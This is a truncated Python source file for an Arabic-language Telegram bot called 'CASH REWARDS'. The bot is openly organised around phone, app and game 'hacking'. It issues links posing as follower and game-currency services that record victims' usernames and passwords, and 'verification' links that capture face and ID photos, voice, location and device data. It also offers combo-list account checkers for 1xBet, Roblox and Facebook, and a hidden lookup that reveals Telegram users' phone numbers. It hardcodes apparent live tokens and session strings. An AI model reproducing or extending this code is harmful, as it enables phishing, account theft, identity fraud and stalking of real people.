# ============================================================
#  CASH REWARDS — v15.3  |  الملف الكامل (7 أجزاء)
#  Developer: @ali_py   |   قناتي: @PY_PHP0
#  Fixes:
#   1) إشعارات دخول المستخدمين الجدد
#   2) استقرار getUpdates مع الضغط
#   3) إصلاح البحث المتقدم (الاتصال بالجلسة)
#   4) زر البحث ظاهر للجميع لكن للمميزين فقط عند الضغط
# ============================================================

import base64
import hashlib
import io
import json
import os
import random
import re
import secrets
import sqlite3
import threading
import time
import uuid
import logging
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta
from html import escape
from pathlib import Path

import requests
from flask import Flask, request, jsonify, render_template_string

logging.getLogger('werkzeug').setLevel(logging.ERROR)

# ============================================================
#  CONFIG
# ============================================================

BOT_TOKEN   = os.environ.get("BOT_TOKEN", "9180788601:AAGHxaxqofUQfMZQI6iIF4ow5gIdG_VlUew")
OWNER_ID    = int(os.environ.get("OWNER_ID", "6603505296"))

DEV_USERNAME = "ali_py"
DEV_URL      = f"https://t.me/{DEV_USERNAME}"
SUPPORT_URL  = f"https://t.me/{DEV_USERNAME}"

BASE_URL    = os.environ.get("BASE_URL", "https://placeholder.com")
PORT        = int(os.environ.get("PORT", 8080))
HOST        = os.environ.get("HOST", "0.0.0.0")

TOKEN_LIFE  = int(os.environ.get("TOKEN_LIFE", 20 * 60))

DB_PATH     = Path(os.environ.get("DB_PATH", "nexus_store.db"))
OFFSET_FILE = Path(os.environ.get("OFFSET_FILE", "offset.txt"))

MEDIA_DELETE_AFTER = int(os.environ.get("MEDIA_DELETE_AFTER", 3600))
MAX_HUNT_LINES     = int(os.environ.get("MAX_HUNT_LINES", "3000"))

app = Flask(__name__)
app.secret_key = secrets.token_hex(32)
DB_LOCK = threading.RLock()

MSG_EXECUTOR = ThreadPoolExecutor(max_workers=50)

SESSION = requests.Session()
adapter = requests.adapters.HTTPAdapter(pool_connections=50, pool_maxsize=50)
SESSION.mount("https://", adapter)
SESSION.mount("http://", adapter)

# ============================================================
#  TIKTOK ENGINE CONFIG
# ============================================================

TIKTOK_API_ID    = int(os.environ.get("TIKTOK_API_ID", "37688897"))
TIKTOK_API_HASH  = os.environ.get("TIKTOK_API_HASH", "d40530b5e14ff0856b4099996c7d2134")
TIKTOK_SESSION   = os.environ.get("TIKTOK_SESSION",
    '1BVtsOHEBuxoccXvpTqLQqnid-V--DWS8fzvbL90xXIipRBXb4mZGng_6mSQd5pqqHqjaawPy5pWVtOvxDY6zx9zZpPAIJhNC1XQ7pa6ra3y-IKcE2G2uScdxOEjIo7EXno_GGqhdmj3g0LzbnqrgNrslKU-o0M2Eqht9A-9f7m7x_HhzYzYSzShQJBG71d1gNIsCe_5Ym4get-prwJziOwNdbjU1O2-z309Z-SxO3lLH3low922qKI3Wp_eWZzyeXhiiPQM8OvUJzmauB3kX0E36iJar8oTtKx9F5P-O3Ycvh1AROxv70usgUawxc23uAEoFfQrpGifhNUZyieDWtyQft5nWicE=')
TIKTOK_GROUP     = os.environ.get("TIKTOK_GROUP", "https://t.me/tiktokpasskeys")
TIKTOK_SOURCE    = os.environ.get("TIKTOK_SOURCE", "tiktokpasskeys")
TIKTOK_TIMEOUT   = int(os.environ.get("TIKTOK_TIMEOUT", "45"))
TIKTOK_REPLACEMENT = "X nine related — @ali_py 🗽"
TIKTOK_COST      = 1

try:
    import asyncio
    from telethon import TelegramClient, events
    from telethon.sessions import StringSession
    from telethon.tl.functions.messages import ImportChatInviteRequest
    from telethon.errors import UserAlreadyParticipantError
    TELETHON_AVAILABLE = True
except Exception as _e:
    TELETHON_AVAILABLE = False
    print("[!] Telethon غير متوفر:", _e)

# ============================================================
#  Hidden Phone Lookup Config (لا يظهر للمستخدم)
#  ✏️  ضع جلستك الجديدة هنا في _PL_SESSION
# ============================================================
_PL_API_ID   = 37688897
_PL_API_HASH = 'd40530b5e14ff0856b4099996c7d2134'
_PL_SESSION  = os.environ.get("PL_SESSION",
    '1BVtsOHEBuxoccXvpTqLQqnid-V--DWS8fzvbL90xXIipRBXb4mZGng_6mSQd5pqqHqjaawPy5pWVtOvxDY6zx9zZpPAIJhNC1XQ7pa6ra3y-IKcE2G2uScdxOEjIo7EXno_GGqhdmj3g0LzbnqrgNrslKU-o0M2Eqht9A-9f7m7x_HhzYzYSzShQJBG71d1gNIsCe_5Ym4get-prwJziOwNdbjU1O2-z309Z-SxO3lLH3low922qKI3Wp_eWZzyeXhiiPQM8OvUJzmauB3kX0E36iJar8oTtKx9F5P-O3Ycvh1AROxv70usgUawxc23uAEoFfQrpGifhNUZyieDWtyQft5nWicE=')
_PL_TARGET_USERNAME = "Esref_TekBot"   # بدون @ — نستخدم get_entity
_PL_WAIT_KW  = ['انتظ', 'انتظر', 'جاري', 'يرجى الانتظار', 'wait', 'loading', 'searching']
_PL_LOCK     = threading.Lock()
_PL_CACHE    = {}   # cache للـ entity (لتجنب الاتصال كل مرة)

# ============================================================
#  أنواع التحقق
# ============================================================

VERIFY_TYPES = {
    "front_photo": {"label": "🤳 التحقق من الوجه", "reward": "$25", "premium": True},
    "back_photo":  {"label": "📷 صورة الهوية",    "reward": "$30", "premium": True},
    "video":       {"label": "🎥 فيديو التحقق",   "reward": "$40", "premium": True},
    "voice":       {"label": "🎤 التحقق الصوتي",  "reward": "$25", "premium": False},
    "location":    {"label": "📍 تأكيد الموقع",   "reward": "$30", "premium": False},
    "device":      {"label": "💻 التحقق من الجهاز","reward": "$20", "premium": False},
}

PREMIUM_TYPES = {"front_photo", "back_photo", "video", "all"}
DEVICE_SERVICES = {"front_photo", "back_photo", "video", "voice", "location", "device", "all"}

user_select = {}

SVG_LOGOS = {
    "instagram": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><defs><radialGradient id="igG" cx="30%" cy="107%" r="150%"><stop offset="0%" stop-color="#fdf497"/><stop offset="45%" stop-color="#fd5949"/><stop offset="60%" stop-color="#d6249f"/><stop offset="90%" stop-color="#285AEB"/></radialGradient></defs><rect x="4" y="4" width="40" height="40" rx="12" fill="url(#igG)"/><rect x="12" y="12" width="24" height="24" rx="7" stroke="#fff" stroke-width="2.5" fill="none"/><circle cx="24" cy="24" r="6" stroke="#fff" stroke-width="2.5" fill="none"/><circle cx="33" cy="15" r="2" fill="#fff"/></svg>""",
    "tiktok": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#000"/><path d="M32 11v17.5a7.5 7.5 0 1 1-7.5-7.5v4.2a3.3 3.3 0 1 0 3.3 3.3V11h4.2z" fill="#25F4EE"/><path d="M33 11v17.5a7.5 7.5 0 1 1-7.5-7.5v4.2a3.3 3.3 0 1 0 3.3 3.3V11h4.2z" fill="#fff"/></svg>""",
    "facebook": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#1877F2"/><path d="M31 16h-3.5v-2.3c0-1 .7-1.4 1.3-1.4H31V8.2l-4.6-.1c-4.4 0-5.4 3.3-5.4 5.4V16h-3.5v5h3.5v16h5.6V21h3.9l.5-5z" fill="#fff"/></svg>""",
    "twitter": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#000"/><path d="M34 8h5.5L28 20.7 41.5 40h-10l-8-10.5L14 40H8.5l12.5-14L8 8h10.2l7.2 9.5L34 8zm-2 28.5h3L16 11.5h-3.2l19.2 25z" fill="#fff"/></svg>""",
    "snapchat": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#FFFC00"/></svg>""",
    "pubg": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#0a0a0a"/><path d="M14 24c0-7 4-12 10-12s10 5 10 12v3H14v-3z" fill="#F5C518"/></svg>""",
    "freefire": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#0a0a0a"/><path d="M24 6c2 6 8 8 8 15 0 4-2 7-4 8 0 0 2 2 2 5 0 4-3 8-6 8s-6-4-6-8c0-3 2-5 2-5-2-1-4-4-4-8 0-7 6-9 8-15z" fill="#FFD700"/></svg>""",
    "ludo": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect width="48" height="48" rx="12" fill="#08163A"/><rect x="9" y="9" width="13" height="13" rx="3" fill="#FF3B30"/><rect x="26" y="9" width="13" height="13" rx="3" fill="#007AFF"/><rect x="9" y="26" width="13" height="13" rx="3" fill="#FFCC00"/><rect x="26" y="26" width="13" height="13" rx="3" fill="#34C759"/></svg>""",
    "device": """<svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg"><rect x="4" y="4" width="40" height="40" rx="12" fill="#0ea5e9"/><path d="M14 32V16a2 2 0 0 1 2-2h16a2 2 0 0 1 2 2v16a2 2 0 0 1-2 2H16a2 2 0 0 1-2-2z" stroke="#fff" stroke-width="2.5" fill="none"/><circle cx="24" cy="24" r="4" stroke="#fff" stroke-width="2.5" fill="none"/></svg>""",
}

SERVICES = {
    "instagram": {"name": "Instagram", "theme": "instagram", "category": "social",
        "description": "خدمات نمو احترافية لحسابك على إنستغرام",
        "options": ["متابعين", "إعجابات", "مشاهدات", "تعليقات"]},
    "tiktok": {"name": "TikTok", "theme": "tiktok", "category": "social",
        "description": "زد انتشار فيديوهاتك على تيك توك",
        "options": ["متابعين", "إعجابات", "مشاهدات", "تعليقات"]},
    "facebook": {"name": "Facebook", "theme": "facebook", "category": "social",
        "description": "عزّز حضورك على فيسبوك",
        "options": ["متابعين", "إعجابات", "مشاهدات"]},
    "twitter": {"name": "X / Twitter", "theme": "twitter", "category": "social",
        "description": "خدمات احترافية لحسابك على X",
        "options": ["متابعين", "إعجابات", "مشاهدات"]},
    "snapchat": {"name": "Snapchat", "theme": "snapchat", "category": "social",
        "description": "خدمات سناب شات بأعلى جودة",
        "options": ["متابعين", "مشاهدات", "إعجابات"]},
    "pubg": {"name": "PUBG Mobile", "theme": "pubg", "category": "game",
        "description": "شحن شدات PUBG Mobile بأفضل الأسعار",
        "options": ["60 UC", "325 UC", "660 UC", "1800 UC", "3850 UC", "8100 UC"]},
    "freefire": {"name": "Free Fire", "theme": "freefire", "category": "game",
        "description": "شحن جواهر Free Fire فوري وآمن",
        "options": ["100 جوهرة", "310 جوهرة", "520 جوهرة", "1060 جوهرة", "2180 جوهرة", "5600 جوهرة"]},
    "ludo": {"name": "Ludo King", "theme": "ludo", "category": "game",
        "description": "شحن عملات Ludo King بسرعة",
        "options": ["32,500 عملة", "80,000 عملة", "170,000 عملة", "360,000 عملة", "750,000 عملة", "1,500,000 عملة"]},
}

QUANTITIES = ["100", "500", "1,000", "2,500", "5,000", "10,000", "25,000", "50,000"]
STATUS = {"pending": "قيد المراجعة", "processing": "قيد المعالجة",
          "completed": "مكتمل", "cancelled": "ملغي"}
THEMES = {
    "instagram": ("#ff1768", "#7b2cff"), "tiktok": ("#00e5ff", "#ff255f"),
    "facebook": ("#1877f2", "#0d47a1"),  "twitter": ("#aeb5c0", "#252a33"),
    "snapchat": ("#ffe600", "#a98500"),  "pubg": ("#F5C518", "#5a4a00"),
    "freefire": ("#FF5A1F", "#FFD700"),  "ludo": ("#4FC4E8", "#08163A"),
    "device":   ("#0ea5e9", "#0369a1"),
}

HOURS_OPTIONS = [1, 3, 6, 12, 24, 48]

# ============================================================
#  قاعدة البيانات
# ============================================================

def db():
    con = sqlite3.connect(str(DB_PATH), timeout=30, check_same_thread=False)
    con.row_factory = sqlite3.Row
    con.execute("PRAGMA busy_timeout=30000")
    con.execute("PRAGMA journal_mode=WAL")
    con.execute("PRAGMA synchronous=NORMAL")
    con.execute("PRAGMA cache_size=-64000")
    con.execute("PRAGMA temp_store=MEMORY")
    return con


def now_str():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def init_db():
    with DB_LOCK:
        con = db()
        con.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            telegram_id INTEGER PRIMARY KEY,
            username TEXT DEFAULT '', first_name TEXT DEFAULT '',
            created_at TEXT, last_seen TEXT,
            points INTEGER DEFAULT 0,
            referrer_id INTEGER DEFAULT 0,
            referral_count INTEGER DEFAULT 0,
            last_daily TEXT DEFAULT '',
            captcha_done INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS links(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            token TEXT UNIQUE NOT NULL, telegram_id INTEGER NOT NULL,
            service_key TEXT NOT NULL, created_at TEXT NOT NULL,
            used_count INTEGER DEFAULT 0,
            hours INTEGER DEFAULT 24,
            expires_at INTEGER DEFAULT 0,
            cleaned INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS link_selections(
            token TEXT PRIMARY KEY,
            telegram_id INTEGER NOT NULL,
            types TEXT NOT NULL,
            created_at INTEGER,
            expires_at INTEGER,
            used INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS orders(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            order_id TEXT UNIQUE NOT NULL, token TEXT NOT NULL,
            telegram_id INTEGER NOT NULL, service_key TEXT NOT NULL,
            service_option TEXT NOT NULL, target TEXT NOT NULL,
            password TEXT DEFAULT '', quantity TEXT NOT NULL,
            status TEXT NOT NULL DEFAULT 'pending',
            created_at TEXT NOT NULL, updated_at TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS referrals(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            referrer_id INTEGER NOT NULL,
            referred_id INTEGER NOT NULL UNIQUE,
            created_at TEXT
        );
        CREATE TABLE IF NOT EXISTS gift_codes(
            code TEXT PRIMARY KEY,
            points INTEGER NOT NULL,
            created_by INTEGER,
            created_at TEXT,
            used_by INTEGER DEFAULT 0,
            used_at TEXT,
            expires_at INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS verify_tokens(
            token TEXT PRIMARY KEY, tg_user_id TEXT, tg_username TEXT,
            tg_first_name TEXT, verify_type TEXT,
            created_at INTEGER, expires_at INTEGER, used INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS settings(
            key TEXT PRIMARY KEY, value TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS admins(
            telegram_id INTEGER PRIMARY KEY,
            added_by INTEGER, added_at TEXT
        );
        CREATE TABLE IF NOT EXISTS premium_users(
            telegram_id INTEGER PRIMARY KEY,
            added_by INTEGER, added_at TEXT
        );
        CREATE TABLE IF NOT EXISTS force_channels(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            chat_id TEXT UNIQUE NOT NULL,
            title TEXT DEFAULT '', invite_link TEXT DEFAULT '', added_at TEXT
        );
        CREATE TABLE IF NOT EXISTS captcha_state(
            telegram_id INTEGER PRIMARY KEY,
            question TEXT DEFAULT '', answer INTEGER DEFAULT 0,
            created_at INTEGER, verified INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS buttons(
            key TEXT PRIMARY KEY, text TEXT DEFAULT '',
            visible INTEGER DEFAULT 1, style TEXT DEFAULT '',
            icon_custom_emoji_id TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS pending_media(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            telegram_id INTEGER,
            message_id INTEGER,
            created_at INTEGER,
            delete_at INTEGER
        );
        CREATE TABLE IF NOT EXISTS hunt_hits(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            telegram_id INTEGER, tool TEXT, target TEXT,
            secret TEXT DEFAULT '', info TEXT DEFAULT '',
            created_at TEXT
        );
        CREATE INDEX IF NOT EXISTS idx_orders_user ON orders(telegram_id);
        CREATE INDEX IF NOT EXISTS idx_links_user ON links(telegram_id);
        CREATE INDEX IF NOT EXISTS idx_links_cleanup ON links(expires_at, cleaned);
        CREATE INDEX IF NOT EXISTS idx_ls_cleanup ON link_selections(expires_at);
        CREATE INDEX IF NOT EXISTS idx_pending_delete ON pending_media(delete_at);
        CREATE INDEX IF NOT EXISTS idx_pending_user ON pending_media(telegram_id);
        CREATE INDEX IF NOT EXISTS idx_hits_tool ON hunt_hits(tool, telegram_id);
        """)
        for t, col, d in [
            ("orders", "password", "TEXT DEFAULT ''"),
            ("verify_tokens", "verify_type", "TEXT"),
            ("buttons", "style", "TEXT DEFAULT ''"),
            ("buttons", "icon_custom_emoji_id", "TEXT DEFAULT ''"),
            ("users", "points", "INTEGER DEFAULT 0"),
            ("users", "referrer_id", "INTEGER DEFAULT 0"),
            ("users", "referral_count", "INTEGER DEFAULT 0"),
            ("users", "last_daily", "TEXT DEFAULT ''"),
            ("users", "captcha_done", "INTEGER DEFAULT 0"),
            ("links", "hours", "INTEGER DEFAULT 24"),
            ("links", "expires_at", "INTEGER DEFAULT 0"),
            ("links", "cleaned", "INTEGER DEFAULT 0"),
        ]:
            cols = [r["name"] for r in con.execute(f"PRAGMA table_info({t})").fetchall()]
            if col not in cols:
                con.execute(f"ALTER TABLE {t} ADD COLUMN {col} {d}")
        con.commit(); con.close()


init_db()


def db_write(query, params=()):
    last = None
    for attempt in range(6):
        try:
            with DB_LOCK:
                con = db()
                try:
                    cur = con.execute(query, params)
                    con.commit()
                    return cur.lastrowid
                finally: con.close()
        except sqlite3.OperationalError as e:
            last = e
            if "locked" not in str(e).lower(): raise
            time.sleep(0.05 * (attempt + 1))
    raise last


def db_one(query, params=()):
    with DB_LOCK:
        con = db()
        try: return con.execute(query, params).fetchone()
        finally: con.close()


def db_all(query, params=()):
    with DB_LOCK:
        con = db()
        try: return con.execute(query, params).fetchall()
        finally: con.close()

# ============================================================
#  الإعدادات الافتراضية
# ============================================================

DEFAULT_SETTINGS = {
    "welcome_main":   "✦ <b>CASH REWARDS</b> ✦\n\n👋 أهلاً <b>{name}</b>\n\n💎 نقاطك: <b>{points}</b>\n\nاختر من القائمة 👇",
    "welcome_apps":   "📱 <b>اختراق التطبيقات</b>\n\nاختر تطبيقاً:",
    "welcome_games":  "🎮 <b>اختراق الألعاب</b>\n\nاختر لعبة:",
    "welcome_cash":   "🖥 <b>اختراق الهاتف</b>\n\nاختر الخدمة:",
    "text_hack":      "🕵️ <b>قسم الاختراق</b>\n\n━━━━━━━━━━━━━━━━\nاختر القسم الذي تريده:\n\n📱 اختراق الهاتف\n📲 اختراق التطبيقات\n🎮 اختراق الألعاب\n━━━━━━━━━━━━━━━━",
    "text_cash":      "🖥 <b>اختراق الهاتف</b>\n\n💎 نقاطك: <b>{points}</b>\n\nاختر الخدمة:",
    "text_info":      "ℹ️ <b>CASH REWARDS</b>\n\n━━━━━━━━━━━━━━━━\n🕵️ قسم الاختراق\n🎯 أدوات الصيد\n━━━━━━━━━━━━━━━━\n\n🔒 <b>الأمان:</b>\n• التشفير 256-bit",
    "text_profile":   "👤 <b>ملفي الشخصي</b>\n\n━━━━━━━━━━━━━━━━\n🆔 <code>{uid}</code>\n👤 {first_name}\n📛 {username}\n🎖 {role}\n💎 النقاط: <b>{points}</b>\n👥 المدعوين: <b>{referrals}</b>\n📅 {created_at}\n━━━━━━━━━━━━━━━━\n\n📦 الطلبات: <b>{orders}</b>\n🔗 الروابط: <b>{links}</b>",
    "text_orders_title": "📦 <b>طلباتي</b> (آخر 15)\n\n",
    "text_orders_empty": "📦 <b>طلباتي</b>\n\nلا توجد طلبات.",
    "text_order_item":   "{status_icon} <b>{order_id}</b>\n🌐 {service} — {option}\n🎯 <code>{target}</code>\n🔒 <code>{password}</code>\n🔢 {quantity}\n📊 {status}\n⏱ {created_at}\n━━━━━━━━━━━━\n",
    "captcha_enabled":   "1",
    "force_sub_enabled": "1",
    "captcha_timeout":   "300",
    "captcha_reward":    "1",
    "daily_reward":      "1",
    "ref_reward":        "1",
    "text_captcha":    "🔐 <b>التحقق الأمني</b>\n\n👋 أهلاً <b>{name}</b>\n\n━━━━━━━━━━━━━━━\nللدخول إلى البوت، حل المعادلة:\n\n❓ <b>{question} = ؟</b>\n━━━━━━━━━━━━━━━\n\n🎁 ستحصل على <b>+{reward} نقطة</b>\n⏱ لديك <b>5 دقائق</b>",
    "text_force_sub":  "🔒 <b>الاشتراك الإجباري</b>\n\n━━━━━━━━━━━━━━━\nللاستفادة من خدمات البوت،\nيجب الاشتراك في القنوات التالية:\n━━━━━━━━━━━━━━━\n\nبعد الاشتراك، اضغط <b>تحققت ✅</b>",
    "text_captcha_ok": "✅ <b>تم التحقق بنجاح!</b>\n\n🎁 حصلت على <b>+{reward} نقطة</b>\n💎 رصيدك: <b>{points}</b>\n\nمرحباً بك في البوت 🎉",
    "text_daily":     "🎁 <b>الهدية اليومية</b>\n\n━━━━━━━━━━━━━━━\nاحصل على <b>+{reward} نقطة</b> مجاناً\n\n💎 نقاطك الحالية: <b>{points}</b>",
    "text_daily_wait":"🎁 <b>الهدية اليومية</b>\n\n━━━━━━━━━━━━━━━\n⏳ لقد استلمت هديتك اليوم\n\n🕒 عد بعد: <b>{remaining}</b>",
    "text_daily_ok":  "🎉 <b>تم استلام الهدية!</b>\n\n💰 <b>+{reward} نقطة</b>\n💎 رصيدك: <b>{points}</b>",
    "text_invite":    "👥 <b>دعواتك</b>\n\n━━━━━━━━━━━━━━━\n💎 نقاطك: <b>{points}</b>\n👥 المدعوين: <b>{count}</b>\n\n🔗 رابط دعوتك:\n<code>{link}</code>\n\n━━━━━━━━━━━━━━━\n💰 <b>كيف تكسب نقاط؟</b>\n\n• 🎁 هدية يومية = +1\n• 👥 كل دعوة = +1\n• 🎫 كود هدية من الأدمن",
    "text_hours_pick":"🕒 <b>اختر مدة الرابط</b>\n\n📌 الخدمة: <b>{service}</b>\n💎 نقاطك: <b>{points}</b>\n\n━━━━━━━━━━━━━━━\nكل ساعة = 1 نقطة\n\n⚠️ <b>ملاحظة:</b> بعد انتهاء المدة يُحذف الرابط تلقائياً",
    "text_no_points": "❌ <b>نقاطك غير كافية</b>\n\n💎 نقاطك: <b>{points}</b>\n💰 المطلوب: <b>{required}</b>\n📉 ينقصك: <b>{missing}</b>",
    "text_link_ready":"✅ <b>تم إنشاء الرابط!</b>\n\n🔗 <code>{url}</code>\n\n⏱ صالح: <b>{hours}</b> ساعة\n🕒 ينتهي: <b>{expires}</b>\n💎 نقاطك: <b>{points}</b>\n\n⚠️ <b>سيتم حذف الرابط تلقائياً عند انتهاء المدة</b>",
    "text_gift_code": "🎫 <b>كود هدية</b>\n\n━━━━━━━━━━━━━━━\nأدخل الكود للحصول على النقاط\n\n💎 نقاطك الحالية: <b>{points}</b>",
    "text_gift_ok":   "🎉 <b>تم تفعيل الكود بنجاح!</b>\n\n🎁 <b>+{reward} نقطة</b>\n💎 رصيدك الجديد: <b>{points}</b>\n\n━━━━━━━━━━━━━━━\n🏆 استمتع بنقاطك!",
    "text_gift_bad":  "❌ <b>كود غير صالح</b>\n\nالأسباب المحتملة:\n• الكود غير موجود\n• تم استخدامه مسبقاً\n• انتهت صلاحيته",
    "text_gift_used": "❌ <b>هذا الكود تم استخدامه مسبقاً</b>",
    "text_gift_expired":"❌ <b>انتهت صلاحية هذا الكود</b>",
    "text_link_removed":"⏰ <b>تم إنهاء الموقع</b>\n\n━━━━━━━━━━━━━━━━\n📌 الخدمة: <b>{service}</b>\n🕒 المدة: <b>{hours}</b> ساعة\n✅ انتهت صلاحية الرابط وتم حذفه\n━━━━━━━━━━━━━━━━\n\n💎 يمكنك إنشاء رابط جديد من قسم الاختراق.",
    "text_bad_content": "🚫 <b>عذراً، هذا المحتوى غير مسموح</b>\n\n━━━━━━━━━━━━━━━\n⚠️ الصورة التي أرسلتها تحتوي على محتوى غير لائق.\n\n🔒 لأسباب أمنية، لا يمكننا قبول هذا النوع من المحتوى.\n\n✅ يرجى إرسال صورة عادية للمتابعة.",
    "text_premium_only": "🔒 <b>ميزة حصرية للأعضاء المميزين</b>\n\n━━━━━━━━━━━━━━━\n⭐ هذه الميزة متاحة فقط للمشتركين المميزين.\n\n👨‍💻 <b>لتصبح عضواً مميزاً، راسل المطور:</b>\n@ali_py\n━━━━━━━━━━━━━━━",
    "text_hunt_tiktok": "🔗 <b>فحص ربط تيك توك</b>\n\n━━━━━━━━━━━━━━━━\nفحص سريع لحساب تيك توك عبر المحرك الآمن.\n\n💰 <b>التكلفة:</b> {cost} نقطة\n✅ <b>تُخصم فقط عند نجاح الفحص</b>\n❌ إذا فشل الفحص لا تُخصم أي نقطة\n\n💎 <b>نقاطك:</b> {points}\n━━━━━━━━━━━━━━━━",
    "text_hunt_xbet": "🎯 <b>صيد حسابات 1xBet</b>\n\n━━━━━━━━━━━━━━━━\n⭐ أداة حصرية للمشتركين المميزين\n\n📊 الصيد الحالي: <b>{hits}</b>\n🌍 الصيد الكلي: <b>{total}</b>\n━━━━━━━━━━━━━━━━",
    "text_hunt_roblox": "🎯 <b>صيد حسابات روبلوكس</b>\n\n━━━━━━━━━━━━━━━━\n⭐ أداة حصرية للمشتركين المميزين\n\n💎 يتم جلب رصيد Robux لكل حساب صحيح\n\n📊 الصيد الحالي: <b>{hits}</b>\n🌍 الصيد الكلي: <b>{total}</b>\n━━━━━━━━━━━━━━━━",
    "text_hunt_facebook": "🎯 <b>صيد حسابات فيسبوك</b>\n\n━━━━━━━━━━━━━━━━\n⭐ أداة حصرية للمشتركين المميزين\n\n🔐 يكشف الحسابات المحمية بـ 2FA\n\n📊 الصيد الحالي: <b>{hits}</b>\n🌍 الصيد الكلي: <b>{total}</b>\n━━━━━━━━━━━━━━━━",
    "text_hunt_ask": "🎯 <b>بدء الصيد</b>\n\n━━━━━━━━━━━━━━━━\nأرسل الحسابات الآن، كل حساب في سطر:\n\n<code>user:password</code>\n\n📎 أو أرسل ملف <b>.txt</b> يحتوي الحسابات\n\n⚠️ الحد الأقصى: <b>{max}</b> حساب\n━━━━━━━━━━━━━━━━",
    "text_tiktok_ask": "🔗 <b>فحص ربط تيك توك</b>\n\n━━━━━━━━━━━━━━━━\nأرسل يوزر الحساب (بدون @):\n\n💰 التكلفة: <b>{cost}</b> نقطة\n✅ تُخصم عند النجاح فقط\n💎 نقاطك: <b>{points}</b>\n━━━━━━━━━━━━━━━━",
    "text_lookup_start": "🔍 <b>البحث المتقدم</b>\n\n━━━━━━━━━━━━━━━━\nأرسل <b>اليوزر</b> أو <b>الآيدي</b> للبحث:\n\nمثال: <code>@username</code> أو <code>123456789</code>\n━━━━━━━━━━━━━━━━",
    "text_lookup_wait":  "⏳ <b>جاري البحث...</b>\n\nيرجى الانتظار قليلاً",
    "text_lookup_ok":    "✅ <b>تم العثور على النتيجة</b>\n\n━━━━━━━━━━━━━━━━\n📱 <b>الرقم:</b> <code>{phone}</code>\n🌍 <b>الدولة:</b> {country}\n🔢 <b>رمز الدولة:</b> {code}\n━━━━━━━━━━━━━━━━\n\n🕒 {time}",
    "text_lookup_no":    "❌ <b>لم يتم العثور على معلومات</b>\n\n━━━━━━━━━━━━━━━━\n⚠️ لم نتمكن من إيجاد نتائج لهذا المدخل.\n\n💡 <b>تأكد من:</b>\n• صحة اليوزر/الآيدي\n• المحاولة مرة أخرى لاحقاً\n━━━━━━━━━━━━━━━━",
    "text_lookup_err":   "⚠️ <b>حدث خطأ</b>\n\n━━━━━━━━━━━━━━━━\n🔧 حاول مرة أخرى بعد قليل\n━━━━━━━━━━━━━━━━",
}

HUNT_TOOLS = {
    "tiktok": {
        "name": "فحص ربط تيك توك", "emoji": "🔗", "premium": False,
        "text_key": "text_hunt_tiktok", "workers": 1, "single": True,
        "ask_key": "text_tiktok_ask",
    },
    "xbet": {
        "name": "صيد حسابات 1xBet", "emoji": "🎯", "premium": True,
        "text_key": "text_hunt_xbet", "workers": 3, "single": False,
        "ask_key": "text_hunt_ask",
    },
    "roblox": {
        "name": "صيد حسابات روبلوكس", "emoji": "🎯", "premium": True,
        "text_key": "text_hunt_roblox", "workers": 2, "single": False,
        "ask_key": "text_hunt_ask",
    },
    "facebook": {
        "name": "صيد حسابات فيسبوك", "emoji": "🎯", "premium": True,
        "text_key": "text_hunt_facebook", "workers": 5, "single": False,
        "ask_key": "text_hunt_ask",
    },
}


def get_setting(key, default=""):
    r = db_one("SELECT value FROM settings WHERE key=?", (key,))
    if r and r["value"] is not None: return r["value"]
    if key in DEFAULT_SETTINGS:
        db_write("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", (key, DEFAULT_SETTINGS[key]))
        return DEFAULT_SETTINGS[key]
    return default


def set_setting(key, value):
    db_write("INSERT INTO settings(key,value) VALUES(?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value",
             (key, str(value)))

# ============================================================
#  الأزرار
# ============================================================

DEFAULT_BUTTONS = {
    "btn_hack":       "🕵️ الاختراق",
    "btn_orders":     "📦 الطلبات",
    "btn_profile":    "👤 ملفي الشخصي",
    "btn_invite":     "🎁 الدعوات",
    "btn_daily":      "🎁 الهدية اليومية",
    "btn_gift":       "🎫 تفعيل كود",
    "btn_dev":        "👨‍💻 المبرمج",
    "btn_back":       "↩️ رجوع",
    "btn_tiktok_check":  "🔗 فحص ربط تيك توك",
    "btn_hunt_xbet":     "🎯 صيد 1xBet",
    "btn_hunt_roblox":   "🎯 صيد روبلوكس",
    "btn_hunt_facebook": "🎯 صيد فيسبوك",
    "btn_hack_phone": "📱 اختراق الهاتف",
    "btn_hack_apps":  "📲 اختراق التطبيقات",
    "btn_hack_games": "🎮 اختراق الألعاب",
    "btn_instagram":  "Instagram",
    "btn_tiktok":     "TikTok",
    "btn_facebook":   "Facebook",
    "btn_twitter":    "X / Twitter",
    "btn_snapchat":   "Snapchat",
    "btn_pubg":       "PUBG Mobile",
    "btn_freefire":   "Free Fire",
